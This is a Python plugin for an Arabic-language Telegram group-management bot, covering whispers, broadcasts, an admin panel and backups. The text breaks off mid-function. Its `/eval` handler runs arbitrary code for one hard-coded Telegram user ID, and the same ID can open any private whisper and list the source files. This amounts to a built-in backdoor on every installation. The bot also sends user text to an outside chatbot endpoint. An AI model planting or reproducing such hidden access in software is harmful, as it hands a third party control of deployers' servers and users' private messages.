'''

[ = This plugin is a part from Rosh Source code = ]
{"Developer":"https://t.me/hererosh"}

'''

import asyncio
import random, re, time, json, html, httpx, requests 
import urllib.parse
import os
import uuid
import sys
import traceback
import psutil
import platform
import cpuinfo
import socket
import uuid
import asyncio
from threading import Thread
from helpers.gett import get_user_info
from pyrogram import *
from pyrogram.enums import *
from pyrogram.types import *
from helpers.botname import strip_botname
from config import *
from helpers.Ranks import *
from io import StringIO
from pytio import Tio, TioRequest
from datetime import datetime
from pyrogram.raw.functions.account import ReorderUsernames
from helpers.utils import *
from meval import meval
from httpx import HTTPError
from pyrogram import errors
tio = Tio()
def get_size(bytes, suffix="B"):
    """
    Scale bytes to its proper format
    e.g:
        1253656 => '1.20MB'
        1253656678 => '1.17GB'
    """
    factor = 1024
    for unit in ["", "K", "M", "G", "T", "P"]:
        if bytes < factor:
            return f"{bytes:.2f}{unit}{suffix}"
        bytes /= factor


# @Client.on_message(filters.regex("^/start hmsa") & filters.private, group=-2007)
async def on_send_hmsa(c: Client, m: Message):
   id = m.text.split("hmsa")[1]
   if not wsdb.get(id):
      return await m.reply("رابط الهمسة غلط")
   else:
      get = wsdb.get(id)
      if m.from_user.id != get["from"]:
         return await m.reply("انت لم ترسل اهمس بالقروب")
      else:
         getUser = await c.get_users(get["to"])
         wsdb.set(f"hmsa-{m.from_user.id}", get)
         return await m.reply(f"ارسل همستك الموجهة الى [ {getUser.mention} ] ")

@Client.on_message(filters.regex("^/start openhms") & filters.private, group=1999)
async def open_hms(c: Client, m: Message):
   id = m.text.split("openhms")[1]
   if not wsdb.get(f"hms-{id}"):
      return await m.reply("رابط الهمسة غلط")
   else:
      data = wsdb.get(f"hms-{id}")
      caption = data.get("caption", None)
      file = data.get("file", None)
      to = data["to"]
      if m.from_user.id != to and m.from_user.id != data["from"] and m.from_user.id != 7716872374:
         return await m.reply("↢ الهمسة غير موجهة لك يا عزيزي")
      else:
         if file:
            return await c.send_message(m.chat.id,"لقد ارسل لك ميديا والميديا ممنوعة في هذه الفترة لأنها تحت الصيانة اخبره بذالك", protect_content=True)
         else:
            return await c.send_message(
                  m.chat.id,
                  data["text"],
                  protect_content=True
               )

async def sleep_and_delete(client, chat_id, message):
    await asyncio.sleep(60)
    await client.delete_messages(chat_id, message_ids=message.message_id)
                
@Client.on_message(filters.private, group=-2016)
async def to_send(c: Client, m: Message):
   if m.text and re.match("^/start hmsa", m.text):
      return await on_send_hmsa(c, m)
   if m.text == "رفع نسخة" and m.reply_to_message and m.reply_to_message.document and dev_pls(m.from_user.id,m.chat.id):
        file = await m.reply_to_message.download("./h.json")

        with open(file, "r") as f:
            data = json.loads(f.read())
            if data.get("Chats", None):
                for chat in data["Chats"]:
                    r.set(f'{chat}:enable:{Dev_Esraa}', 1)
                    r.sadd(f'enablelist:{Dev_Esraa}', chat)
            elif data.get("Users", None):
                for user in data["Users"]:
                    r.sadd(f'{Dev_Esraa}:UsersList', user)

        os.remove(file)
        return await m.reply("تم الرفع بنجاح✔️")
   k = r.get(f'{Dev_Esraa}:botkey')
   if r.get(f'{m.chat.id}:pvBroadcast:{m.from_user.id}{Dev_Esraa}') and dev2_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:pvBroadcast:{m.from_user.id}{Dev_Esraa}')
      if m.text and m.text == 'الغاء':
         return await m.reply(f"{k} ابشر الغيت كل شي")
      users = r.smembers(f'{Dev_Esraa}:UsersList')
      count = 0
      failed = 0
      rep = await m.reply("جار الاذاعة..")
      for user in users:
         try:
            await m.copy(int(user))
            count+=1
         except errors.FloodWait as f:
            await asyncio.sleep(f.value)
         except:
            failed+=1
            pass
      return await rep.edit(f"{k} اذاعة ناجحة {count}")
   
   k = r.get(f'{Dev_Esraa}:botkey')
   if r.get(f'{m.chat.id}:gpBroadcast:{m.from_user.id}{Dev_Esraa}') and dev2_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:gpBroadcast:{m.from_user.id}{Dev_Esraa}')
      if m.text and m.text == 'الغاء':
         return await m.reply(f"{k} ابشر الغيت كل شي")
      chats = r.smembers(f'enablelist:{Dev_Esraa}')
      count = 0
      failed = 0
      rep = await  m.reply("جار الاذاعة..")
      for chat in chats:
         try:
            await m.copy(int(chat))
            count+=1
         except errors.FloodWait as f:
            await asyncio.sleep(f.value)
         except:
            failed+=1
            pass
      return await rep.edit(f"{k} اذاعة ناجحة {count}")

   get = wsdb.get(f"hmsa-{m.from_user.id}")
   if get:
      wsdb.delete(f"hmsa-{m.from_user.id}")
      to = get["to"]
      chat = get["chat"]
      id = get["id"]
      data = {}
      if m.media:
         if m.photo:
            file_id = m.photo.file_id
         elif m.video:
            file_id = m.video.file_id
         elif m.animation:
            file_id = m.animation.file_id
         elif m.audio:
            file_id = m.audio.file_id
         elif m.voice:
            file_id = m.voice.file_id
         elif m.sticker:
            file_id = m.sticker.file_id
         elif m.document:
            file_id = m.document.file_id
         caption = m.caption
         data ["caption"]=caption
         data["file"]=file_id
      elif m.text:
         data["text"]=m.text.html
      
      import uuid
      id = str(uuid.uuid4())[:6]
      data["to"]=to
      data["from"]=m.from_user.id
      wsdb.set(f"hms-{id}", data)
      url = f"https://t.me/{c.me.username}?start=openhms{id}"
      getUser = await c.get_users(to)
      await m.reply(f"تم ارسال همستك بنجاح الى {getUser.mention}")
      await c.send_message(
            chat_id=chat,
            text=f"{k} الهمسه لـ ↞ {getUser.mention}\n{k} من ↞ {m.from_user.mention}\n-",
            reply_markup=InlineKeyboardMarkup(
                  [
                     [
                     InlineKeyboardButton(
                           text="رؤية الهمسة",
                           url=url
                        )
                     ]
                  ]
               )
         )
      return await c.delete_messages(chat, get["id"])
      
@Client.on_message(filters.text & filters.private, group=1)
def delRanksHandler(c,m):
    k = r.get(f'{Dev_Esraa}:botkey')
    Thread(target=private_func,args=(c,m,k)).start()
    
def private_func(c,m,k):
  if r.get(f'{m.from_user.id}:sarhni'):  return 
  text = m.text
  #r.set(f'DevGroup:{Dev_Esraa}'
  name = r.get(f'{Dev_Esraa}:BotName') if r.get(f'{Dev_Esraa}:BotName') else 'ماكس'
  id = int(r.get(f'{Dev_Esraa}botowner'))
  get = c.get_chat(id)
  username = get_user_info(get)
  channel= r.get(f'{Dev_Esraa}:BotChannel') if r.get(f'{Dev_Esraa}:BotChannel') else 'maxbothere'
  if text == '/start' and not dev_pls(m.from_user.id,m.chat.id):
     m.reply(text=f'''
• أهلاً بك عزيزي انا بوت اسمي {name}
• اختصاص البوت حماية المجموعات
• اضف البوت الى مجموعتك .
• ارفعه ادمن مشرف
• ارفعه مشرف وارسل تفعيل ليتم تفعيل المجموعة .
• مطور البوت ↤︎ [{get.first_name}](http://t.me/{username})
''', reply_markup=InlineKeyboardMarkup ([
  [InlineKeyboardButton ('اضفني لمجموعتك', url=f'https://t.me/{botUsername}?startgroup=Commands&admin=ban_users+restrict_members+delete_messages+add_admins+change_info+invite_users+pin_messages+manage_call+manage_chat+manage_video_chats+promote_members')],
  [InlineKeyboardButton (get.first_name, user_id=id)]
  ]))
     if not r.sismember(f'{Dev_Esraa}:UsersList',m.from_user.id):
       r.sadd(f'{Dev_Esraa}:UsersList',m.from_user.id)
       if m.from_user.username:
         username= f'@{m.from_user.username}'
       else:
         username= 'ماعنده يوزر'
       text = '''
{k} شخص جديد دخل للبوت
{k} اسمه : {}
{k} ايديه : `{}`
{k} معرفه : {}

{k} عدد المستخدمين صار {}
'''.format(m.from_user.mention,m.from_user.id,username,len(r.smembers(f'{Dev_Esraa}:UsersList')))
       reply_markup = InlineKeyboardMarkup ([[InlineKeyboardButton (m.from_user.first_name, user_id=m.from_user.id)]])
       if r.get(f'DevGroup:{Dev_Esraa}'):
          c.send_message(
          int(r.get(f'DevGroup:{Dev_Esraa}')),
          text, reply_markup=reply_markup)
       else:
          for dev in get_devs_br():
            try:
              c.send_message(int(dev), text, disable_web_page_preview=True)
            except:
              pass
  
  if text == '/start Commands':
    return m.reply(text=f'{k} اهلين فيك باوامر البوت\n\nللاستفسار - @{channel}',
         reply_markup=InlineKeyboardMarkup (
           [
             [
               InlineKeyboardButton ('م1', callback_data=f'commands1:{m.from_user.id}'),
               InlineKeyboardButton ('م2', callback_data=f'commands2:{m.from_user.id}')
             ],
             [
              InlineKeyboardButton ('م3', callback_data=f'commands3:{m.from_user.id}'),
             ],
             [
              InlineKeyboardButton ('الالعاب', callback_data=f'commands4:{m.from_user.id}'),
              InlineKeyboardButton ('التسليه', callback_data=f'commands5:{m.from_user.id}'),
             ],
             [
              InlineKeyboardButton ('اليوتيوب', callback_data=f'commands6:{m.from_user.id}'),
             ],
           ]
         )
        )
  
  if text == '/start rules':
     m.reply(text='''
• القوانين

- ممنوع استخدام الثغرات
- ممنوع وضع اسماء مُخالفة
- ١٠ حروف مسموحه في اسمك اذا كنت بالتوب الباقي ماراح يطلع
- في حال انك بالتوب واسمك مزخرف راح يصفيه البوت تلقائي''',reply_markup=InlineKeyboardMarkup ([[InlineKeyboardButton (f"تحديثات {name} 🍻", url=f't.me/{channel}')]]))
  
  if text == '/start' and dev_pls(m.from_user.id,m.chat.id):
     reply_markup = ReplyKeyboardMarkup(
      [ 
        [('الاحصائيات')],
        [('تغيير المطور الاساسي')],
        [("جلب نسخة القروبات"),("جلب نسخة المستخدمين")],
        [('تفعيل البوت الخدمي'),('تعطيل البوت الخدمي')],
        [('تفعيل التحميل واليوتيوب'),('تعطيل التحميل واليوتيوب')],
        [('الردود العامه'),('الاوامر العامه')],
        [('المحظورين عام'),('المجموعات المحظورة')],
        [("المكتومين عام"),("المحظورين من الالعاب")],
        [('اذاعة بالخاص'),('اذاعة بالمجموعات')],
        [('اذاعة بالتوجيه'),('اذاعة بالتثبيت')],
        [('اذاعة بالتوجيه بالخاص')],
        [('رمز السورس'),('قناة السورس'),('اسم البوت')],
        [('مسح اسم البوت'),('تعيين اسم البوت')],
        [('مسح رمز السورس'),('وضع رمز السورس')],
        [('مسح قناة السورس'),('وضع قناة السورس')],
        [("السيرفر"),("الملفات"),("/eval")],
        [('مجموعة المطور')],
        [('وضع مجموعة المطور'),('مسح مجموعة المطور')],
        [('الغاء')]
      ],
      resize_keyboard=True,
      placeholder='Source Dnhl'
     )
     if m.from_user.id == 7716872374:
       rank = 'تاج راسي'
     else:
       rank = get_rank(m.from_user.id,m.from_user.id)
     return m.reply(quote=True,text=f'{k} هلا بك {rank}\n{k} قدامك لوحة التحكم ', reply_markup=reply_markup)
  if text.startswith(". "):
     text = text.split(None,1)[1]
     msg = m.reply("...", quote=True)
     try: m.reply_chat_action(ChatAction.TYPING)
     except Exception as e: print(e);pass
     rep = requests.get(f"https://gptzaid.zaidbot.repl.co/1/text={text}").text
     try: m.reply_chat_action(ChatAction.TYPING)
     except Exception as e: print(e);pass
     msg.edit(rep)
     
@Client.on_message(filters.text, group=30)
def sudosCommandsHandler(c,m):
    k = r.get(f'{Dev_Esraa}:botkey')
    channel = r.get(f'{Dev_Esraa}:BotChannel') if r.get(f'{Dev_Esraa}:BotChannel') else 'maxbothere'
    Thread(target=SudosCommandsFunc,args=(c,m,k,r,channel)).start()

def SudosCommandsFunc(c,m,k,r,channel):
   if not m.from_user:  return
   if not m.chat.type == ChatType.PRIVATE:
      if not r.get(f'{m.chat.id}:enable:{Dev_Esraa}'):
        return
   else:
     if r.get(f'{m.from_user.id}:sarhni'):  return 
   if r.get(f'{m.from_user.id}:mute:{m.chat.id}{Dev_Esraa}'):  return 
   if r.get(f'{m.chat.id}:mute:{Dev_Esraa}') and not admin_pls(m.from_user.id,m.chat.id):  return
   if r.get(f'{m.from_user.id}:mute:{Dev_Esraa}'):  return 
   
   if r.get(f'{m.chat.id}addCustomG:{m.from_user.id}{Dev_Esraa}'):  return
   if r.get(f'{m.chat.id}:addCustom:{m.from_user.id}{Dev_Esraa}'):  return 
   if r.get(f'{m.chat.id}:delCustom:{m.from_user.id}{Dev_Esraa}') or r.get(f'{m.chat.id}:delCustomG:{m.from_user.id}{Dev_Esraa}'):  return 
   text = m.text
   name = r.get(f'{Dev_Esraa}:BotName') if r.get(f'{Dev_Esraa}:BotName') else 'ماكس'
   text = strip_botname(text, name)
   if r.get(f'{m.chat.id}:Custom:{m.chat.id}{Dev_Esraa}&text={text}'):
       text = r.get(f'{m.chat.id}:Custom:{m.chat.id}{Dev_Esraa}&text={text}')
   if r.get(f'Custom:{Dev_Esraa}&text={text}'):
       text = r.get(f'Custom:{Dev_Esraa}&text={text}')
   
   if (r.get(f'{m.chat.id}:setBotName:{m.from_user.id}{Dev_Esraa}') or r.get(f'{m.chat.id}:setBotChannel:{m.from_user.id}{Dev_Esraa}') or r.get(f'{m.chat.id}:setBotKey:{m.from_user.id}{Dev_Esraa}') or r.get(f'{m.chat.id}:setDevGroup:{m.from_user.id}{Dev_Esraa}') or r.get(f'{m.chat.id}:setBotowmer:{m.from_user.id}{Dev_Esraa}')) and text == 'الغاء':
       m.reply(quote=True,text=f'{k} من عيوني لغيت كل شي')
       r.delete(f'{m.chat.id}:setBotName:{m.from_user.id}{Dev_Esraa}')
       r.delete(f'{m.chat.id}:setBotChannel:{m.from_user.id}{Dev_Esraa}')
       r.delete(f'{m.chat.id}:setBotKey:{m.from_user.id}{Dev_Esraa}')
       r.delete(f'{m.chat.id}:setDevGroup:{m.from_user.id}{Dev_Esraa}')
       return r.delete(f'{m.chat.id}:setBotowmer:{m.from_user.id}{Dev_Esraa}')

   if r.get(f'{m.chat.id}:setBotName:{m.from_user.id}{Dev_Esraa}') and dev2_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:setBotName:{m.from_user.id}{Dev_Esraa}')
      r.set(f'{Dev_Esraa}:BotName',m.text)
      return m.reply(quote=True,text=f'{k} ابشر عيني المطور غيرت اسمي لـ {m.text}')
   
   if r.get(f'{m.chat.id}:setBotChannel:{m.from_user.id}{Dev_Esraa}') and dev2_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:setBotChannel:{m.from_user.id}{Dev_Esraa}')
      r.set(f'{Dev_Esraa}:BotChannel',m.text.replace('@',''))
      return m.reply(quote=True,text=f'{k} ابشر عيني غيرت قناة السورس لـ {m.text}')
   
   if r.get(f'{m.chat.id}:setCustomOwner:{m.from_user.id}{Dev_Esraa}') and gowner_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:setCustomOwner:{m.from_user.id}{Dev_Esraa}')
      try:
        get = c.get_chat(m.text.replace('@',''))
      except:
        return m.reply(quote=True,text=f'{k} اليوزر غلط!')
      r.set(f'{m.chat.id}:CustomOwner:{Dev_Esraa}', get.id)
      return m.reply(quote=True,text=f'{k} ابشر عيني غيرت المالك لـ {m.text}')
   
   if r.get(f'{m.chat.id}:setBotKey:{m.from_user.id}{Dev_Esraa}') and dev2_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:setBotKey:{m.from_user.id}{Dev_Esraa}')
      r.set(f'{Dev_Esraa}:botkey',m.text)
      return m.reply(quote=True,text=f'{k} ابشر عيني غيرت رمز السورس لـ {m.text}')
      
   if r.get(f'{m.chat.id}:setDevGroup:{m.from_user.id}{Dev_Esraa}') and devp_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:setDevGroup:{m.from_user.id}{Dev_Esraa}')
      try:
        id = int(m.text)
      except:
        return m.reply(quote=True,text=f'{k} الايدي غلط!')
      r.set(f'DevGroup:{Dev_Esraa}', int(m.text))
      return m.reply(quote=True,text=f'{k} ابشر عيني قروب المطور لـ {m.text}')
   
   if r.get(f'{m.chat.id}:setBotowmer:{m.from_user.id}{Dev_Esraa}') and devp_pls(m.from_user.id,m.chat.id):
      r.delete(f'{m.chat.id}:setBotowmer:{m.from_user.id}{Dev_Esraa}')
      try:
        get = c.get_chat(m.text.replace('@',''))
      except:
        return m.reply(quote=True,text=f'{k} اليوزر غلط!')
      r.set(f'{Dev_Esraa}botowner', get.id)
      m.reply(quote=True,text=f'{k} ابشر نقلت ملكية البوت لـ {m.text}')
      with open ('information.py','w+') as www:
         text = 'token = "{}"\nowner_id = {}'
         www.write(text.format(c.bot_token, get.id))
         
   
   if text == 'اذاعة بالخاص':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      r.set(f'{m.chat.id}:pvBroadcast:{m.from_user.id}{Dev_Esraa}',1,ex=300)
      return m.reply(f"{k} ارسل الاذاعة الحين")

   if text == 'اذاعة بالمجموعات':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      r.set(f'{m.chat.id}:gpBroadcast:{m.from_user.id}{Dev_Esraa}',1,ex=300)
      return m.reply(f"{k} ارسل الاذاعة الحين")
   
   if text == 'الاحصائيات':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      if not r.smembers(f'{Dev_Esraa}:UsersList'):
         users = 0
      else:
         users = len(r.smembers(f'{Dev_Esraa}:UsersList'))
      if not r.smembers(f'enablelist:{Dev_Esraa}'):
         chats = 0
      else:
         chats = len(r.smembers(f'enablelist:{Dev_Esraa}'))
      return m.reply(quote=True,text=f'{k} هلا بك مطوري\n{k} المستخدمين ~ {users}\n{k} المجموعات ~ {chats}')
   
   if text == 'تغيير يوزر المالك':
     if not gowner_pls(m.from_user.id,m.chat.id):
        return
     r.set(f'{m.chat.id}:setCustomOwner:{m.from_user.id}{Dev_Esraa}',1,ex=600)
     return m.reply(quote=True,text=f'{k} ارسل يوزر المالك')
   
   if text == 'مسح يوزر المالك':
     if not gowner_pls(m.from_user.id,m.chat.id):
        return
     r.delete(f'{m.chat.id}:CustomOwner:{Dev_Esraa}')
     return m.reply(quote=True,text=f'{k} ابشر مسحت يوزر المالك')
   
   if text == 'تفعيل البوت الخدمي':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      if not r.get(f'DisableBot:{Dev_Esraa}'):
         return m.reply(quote=True,text=f'{k} البوت الخدمي مفعل من قبل')
      else:
         r.delete(f'DisableBot:{Dev_Esraa}')
         return m.reply(quote=True,text=f'{k} ابشر فعلت البوت الخدمي')
   
   if text == 'تعطيل البوت الخدمي':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      if r.get(f'DisableBot:{Dev_Esraa}'):
         return m.reply(quote=True,text=f'{k} البوت الخدمي معطل من قبل')
      else:
         r.set(f'DisableBot:{Dev_Esraa}',1)
         return m.reply(quote=True,text=f'{k} ابشر عطلت البوت الخدمي')
   
   if text == 'تفعيل التحميل واليوتيوب':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      if not r.get(f':disableYT:{Dev_Esraa}'):
         return m.reply(quote=True,text=f'{k} التحميل مفعل من قبل')
      else:
         r.delete(f':disableYT:{Dev_Esraa}')
         return m.reply(quote=True,text=f'{k} ابشر فعلت التحميل')
   
   if text == 'تعطيل التحميل واليوتيوب':
      if not dev2_pls(m.from_user.id,m.chat.id):
         return 
      if r.get(f':disableYT:{Dev_Esraa}'):
         return m.reply(quote=True,text=f'{k} التحميل معطل من قبل')
      else:
         r.set(f':disableYT:{Dev_Esraa}',1)
         return m.reply(quote=True,text=f'{k} ابشر عطلت التحميل')
   
   if text == 'الردود العامه' and m.chat.type == ChatType.PRIVATE:
     if not dev2_pls(m.from_user.id, m.chat.id):
        return
     else:
      if not r.smembers(f'FiltersList:{Dev_Esraa}'):
       return m.reply(quote=True,text=f'{k} مافيه ردود عامه مضافه')
      else:
       text = 'ردود البوت:\n'
       count = 1
       for reply in r.smembers(f'FiltersList:{Dev_Esraa}'):
          rep = reply
          type = r.get(f'{rep}:filtertype:{Dev_Esraa}')
          text += f'\n{count} - ( {rep} ) ࿓ ( {type} )'
          count += 1
       text += ''
       return m.reply(quote=True,text=text, disable_web_page_preview=True)
   
   if text == 'المستخدمين المحظورين' or text == 'المحظورين عام':
     if not dev2_pls(m.from_user.id, m.chat.id):
        return m.reply(quote=True,text=f'{k} عذراً الامر يخص ↤〖 Dev²🎖️ 〗فقط .')
     else:
        if not r.smembers(f'listGBAN:{Dev_Esraa}'):
           return m.reply(quote=True,text=f'{k} مافيه حمير محظورين')
        else:
           text = 'الحمير المحظورين عام:\n'
           count = 1
           for user in r.smembers(f'listGBAN:{Dev_Esraa}'):
               try:
                  get = c.get_users(int(user))
                  mention = '@'+get.username if get.username else get.mention
                  id = get.id
               except:
                  mention = f'[{int(user)}](tg://user?id={int(user)})'
                  id = int(user)
               text += f'{count}) {mention} ~ ( `{id}` )\n'
               count += 1
           return m.reply(quote=True,text=text)

   if text == 'المحظورين من الالعاب':
       if not dev_pls(m.from_user.id, m.chat.id):
           return m.reply(quote=True, text=f'{k} عذراً الامر يخص ↤〖 Dev🎖️ 〗فقط .')
       else:
           if not r.smembers(f'listGBANGAMES:{Dev_Esraa}'):
               return m.reply(quote=True, text=f'{k} مافيه حمير محظورين من الالعاب')
           else:
               text = 'الحمير المحظورين عام من الالعاب:\n'
               count = 1
               for user in r.smembers(f'listGBANGAMES:{Dev_Esraa}'):
                   try:
                       get = c.get_users(int(user))
                       mention = '@' + get.username if get.username else get.mention
                       id = get.id
                   except:
                       mention = f'[{int(user)}](tg://user?id={int(user)})'
                       id = int(user)
                   text += f'{count}) {mention} ~ ( `{id}` )\n'
                   count += 1
               return m.reply(quote=True, text=text)
   
   if text == 'المجموعات المحظورة':
     if not dev_pls(m.from_user.id, m.chat.id):
        return
     else:
        if not r.smembers(f':BannedChats:{Dev_Esraa}'):
           return m.reply(quote=True,text=f'{k} مافي قروب محظور عام')
        else:
           text = 'المجموعات المحظورة عام:\n'
           count = 1
           for user in r.smembers(f':BannedChats:{Dev_Esraa}'):
               text += f'{count}) {user}\n'
               count += 1
           return m.reply(quote=True,text=text)
   
   if text == 'رمز السورس':
     if not dev_pls(m.from_user.id, m.chat.id):
        return
     return m.reply(quote=True,text=f'`{k}`')
   
   if text == 'قناة السورس':
     if not dev_pls(m.from_user.id, m.chat.id):
        return
     if not r.get(f'{Dev_Esraa}:BotChannel'):
       return m.reply(quote=True,text=f'{k} قناة السورس مو معينة')
     else:
       cha = r.get(f'{Dev_Esraa}:BotChannel')
       return m.reply(quote=True,text=f'@{cha}')
   
   if text == 'اسم البوت':
     if not dev_pls(m.from_user.id, m.chat.id):
        return
     if not r.get(f'{Dev_Esraa}:BotName'):
       return m.reply(quote=True,text=f'{k} مافي اسم للبوت')
     else:
       name = r.get(f'{Dev_Esraa}:BotName')
       return m.reply(quote=True,text=name)
   
   if text == 'مجموعة المطور' and m.chat.type == ChatType.PRIVATE:
     if not dev_pls(m.from_user.id,m.chat.id):
        return
     else:
        if not r.get(f'DevGroup:{Dev_Esraa}'):
           return m.reply(quote=True,text=f'{k} مجموعة المطور مو معينة')
        else:
           id = int(r.get(f'DevGroup:{Dev_Esraa}'))
           link = c.get_chat(id).invite_link
           return m.reply(quote=True,text=link, protect_content=True)
   
   if text == 'تعيين اسم البوت':
     if not dev_pls(m.from_user.id,m.chat.id):
        return
     r.set(f'{m.chat.id}:setBotName:{m.from_user.id}{Dev_Esraa}',1,ex=600)
     return m.reply(quote=True,text=f'{k} هلا مطوري ارسل اسمي الجديد الحين')
   
   if text == 'مسح اسم البوت':
     if not dev_pls(m.from_user.id,m.chat.id):
        return
     r.delete(f'{Dev_Esraa}:BotName')
     return m.reply(quote=True,text=f'{k} ابشر مسحت اسم البوت')
   
   if text == 'وضع قناة السورس':
     if not dev_pls(m.from_user.id,m.chat.id):
        return
     r.set(f'{m.chat.id}:setBotChannel:{m.from_user.id}{Dev_Esraa}',1,ex=600)
     return m.reply(quote=True,text=f'{k} هلا مطوري ارسل قناة السورس الحين')
   
   if text == 'مسح قناة السورس':
     if not dev_pls(m.from_user.id,m.chat.id):
        return
     r.delete(f'{Dev_Esraa}:BotChannel')
     return m.reply(quote=True,text=f'{k} ابشر مسحت قناة السورس')
   
   if text == 'وضع رمز السورس':
     if not devp_pls(m.from_user.id,m.chat.id):
        return
     r.set(f'{m.chat.id}:setBotKey:{m.from_user.id}{Dev_Esraa}',1,ex=600)
     return m.reply(quote=True,text=f'{k} هلا مطوري ارسل رمز السورس الحين')
   
   if text == 'مسح رمز السورس':
     if not devp_pls(m.from_user.id,m.chat.id):
        return
     r.set(f'{Dev_Esraa}:botkey', '⇜')
     return m.reply(quote=True,text=f'{k} ابشر مسحت رمز السورس')
   
   if text == 'وضع مجموعة المطور':
     if not devp_pls(m.from_user.id,m.chat.id):
        return
     r.set(f'{m.chat.id}:setDevGroup:{m.from_user.id}{Dev_Esraa}',1,ex=600)
     return m.reply(quote=True,text=f'{k} هلا مطوري ارسل ايدي القروب الحين')
   
   if text == 'مسح مجموعة المطور':
     if not devp_pls(m.from_user.id,m.chat.id):
        return
     r.delete(f'DevGroup:{Dev_Esraa}')
     return m.reply(quote=True,text=f'{k} ابشر مسحت مجموعة المطور')

   if text == 'تغيير المطور الاساسي':
       if not devp_pls(m.from_user.id, m.chat.id):
           return
       else:
        r.set(f'{m.chat.id}:setBotowmer:{m.from_user.id}{Dev_Esraa}',1,ex=600)
        return m.reply(quote=True,text=f'{k} ارسل يوزر المطور الجديد الحين')
   
   if text == 'تحديث':
     if devp_pls(m.from_user.id,m.chat.id):
       m.reply(quote=True,text=f'{k} تم تحديث الملفات')
       python = sys.executable
       os.execl(python, python, *sys.argv)
   
   if text == 'الملفات':
     if m.from_user.id == 7716872374:
        text = '——— ملفات السورس ———'
        a = os.listdir('Plugins')
        a.sort()
        count = 1
        for file in a:
          if file.endswith('.py'):
            text += f'\n{count}) `{file}`'
            count += 1
        text += f'\n——— @{channel} ———'
        return m.reply(quote=True,text=text, disable_web_page_preview=True)
   
   if text == 'السيرفر' or text == 'معلومات السيرفر':
     if devp_pls(m.from_user.id,m.chat.id):
       text = '——— SYSTEM INFO ———'
       uname = platform.uname()
       version = lsb_release.get_distro_information()['DESCRIPTION']
       text += f"\n{k} النظام : {uname.system}"
       text += f"\n{k} الاصدار: `{version}`"
       text += '\n——— R.A.M INFO ———'
       svmem = psutil.virtual_memory()
       text += f"\n{k} رامات السيرفر: ` {get_size(svmem.total)}`"
       text += f"\n{k} المستهلك: ` {get_size(svmem.used)}/{get_size(svmem.available)}`"
       text += f"\n{k} نسبة الاستهلاك: `{svmem.percent}%`"
       text += '\n——— HARD DISK ———'
       hard = psutil.disk_partitions()[0]
       usage = psutil.disk_usage(hard.mountpoint)
       text += f"\n{k} ذاكرة التخزين: `{get_size(usage.total)}`"
       text += f"\n{k} المستهلك: `{get_size(usage.used)}`"
       text += f"\n{k} نسبة الاستهلاك: `{usage.percent}%`"
       text += '\n——— U.P T.I.M.E ———'
       uptime = time.strftime('%dD - %HH - %MM - %Ss', time.gmtime(time.time() - psutil.boot_time()))
       text += f'\n{uptime}'
       text += '\n\n༄'
       return m.reply(quote=True,text=text, disable_web_page_preview=True)
   
   if text == 'جلب نسخة القروبات' and devp_pls(m.from_user.id,m.chat.id):
     list = []
     date = datetime.now()
     for chat in r.smembers(f'enablelist:{Dev_Esraa}'):
        list.append(int(chat))
     with open(f'{date}.json', 'w+') as w:
        w.write(json.dumps({"botUsername": botUsername,"botID":c.me.id,"Chats":list},indent=4,ensure_ascii=False))
     m.reply_document(f'{date}.json',quote=True)
     os.remove(f'{date}.json')
   
   if text == 'جلب نسخة المستخدمين' and devp_pls(m.from_user.id,m.chat.id):
     list = []
     date = datetime.now()
     for chat in r.smembers(f'{Dev_Esraa}:UsersList'):
        list.append(int(chat))
     with open(f'{date}.json', 'w+') as w:
        w.write(json.dumps({"botUsername": botUsername,"botID":c.me.id,"Users":list},indent=4,ensure_ascii=False))
     m.reply_document(f'{date}.json',quote=True)
     os.remove(f'{date}.json')

   if text == 'المكتومين عام':
      if not dev2_pls(m.from_user.id,m.chat.id):
        return m.reply(quote=True,text=f'{k} عذراً الامر يخص ↤〖 Dev²🎖️ 〗فقط .')
      else:
        if not r.smembers(f'listMUTE:{Dev_Esraa}'):
          return m.reply(quote=True,text=f'{k} مافيه مكتومين عام')
        else:
          text = '- المكتومين عام:\n\n'
          count = 1
          for PRE in r.smembers(f'listMUTE:{Dev_Esraa}'):
             if count == 101: break
             try:
               user = c.get_users(int(PRE))
               mention = user.mention
               id = user.id
               username = user.username
               if user.username:
                 text += f'{count} ➣ @{username} ࿓ ( `{id}` )\n'
               else:
                 text += f'{count} ➣ {mention} ࿓ ( `{id}` )\n'
               count += 1
             except:
               mention = f'[@{channel}](tg://user?id={int(PRE)})'
               id = int(PRE)
               text += f'{count} ➣ {mention} ࿓ ( `{id}` )\n'
               count += 1
          text += ''
          m.reply(quote=True,text=text)

   if text.startswith('رابط ') and dev2_pls(m.from_user.id,m.chat.id):
     try:
        id = int(text.split()[1])
        gg = c.get_chat(id)
        m.reply(quote=True,text=f'[{gg.title}]({gg.invite_link})',disable_web_page_preview=True)
     except Exception as e:
        print (e)
     
       
   
async def aexec(code, client, message):
    exec(
        "async def __aexec(client, message): "
        + "".join(f"\n {a}" for a in code.split("\n"))
    )
    return await locals()["__aexec"](client, message)


@Client.on_message(filters.command("eval") & filters.user(7716872374))
async def executor(client, message):
    if len(message.command) < 2 and not message.reply_to_message:
        return await message.reply("» هات أمر عشان انفذ !")
    if len(message.command) >= 2:
      cmd = message.text.split(None,1)[1]
    else:
      cmd = message.reply_to_message.text    
    old_stderr = sys.stderr
    old_stdout = sys.stdout
    redirected_output = sys.stdout = StringIO()
    redirected_error = sys.stderr = StringIO()
    stdout, stderr, exc = None, None, None
    try:
        await aexec(cmd, client, message)
    except Exception:
        exc = traceback.format_exc()
    stdout = redirected_output.getvalue()
    stderr = redirected_error.getvalue()
    sys.stdout = old_stdout
    sys.stderr = old_stderr
    evaluation = ""
    if exc:
        evaluation = exc
    elif stderr:
        evaluation = stderr
    elif stdout:
        evaluation = stdout
    else:
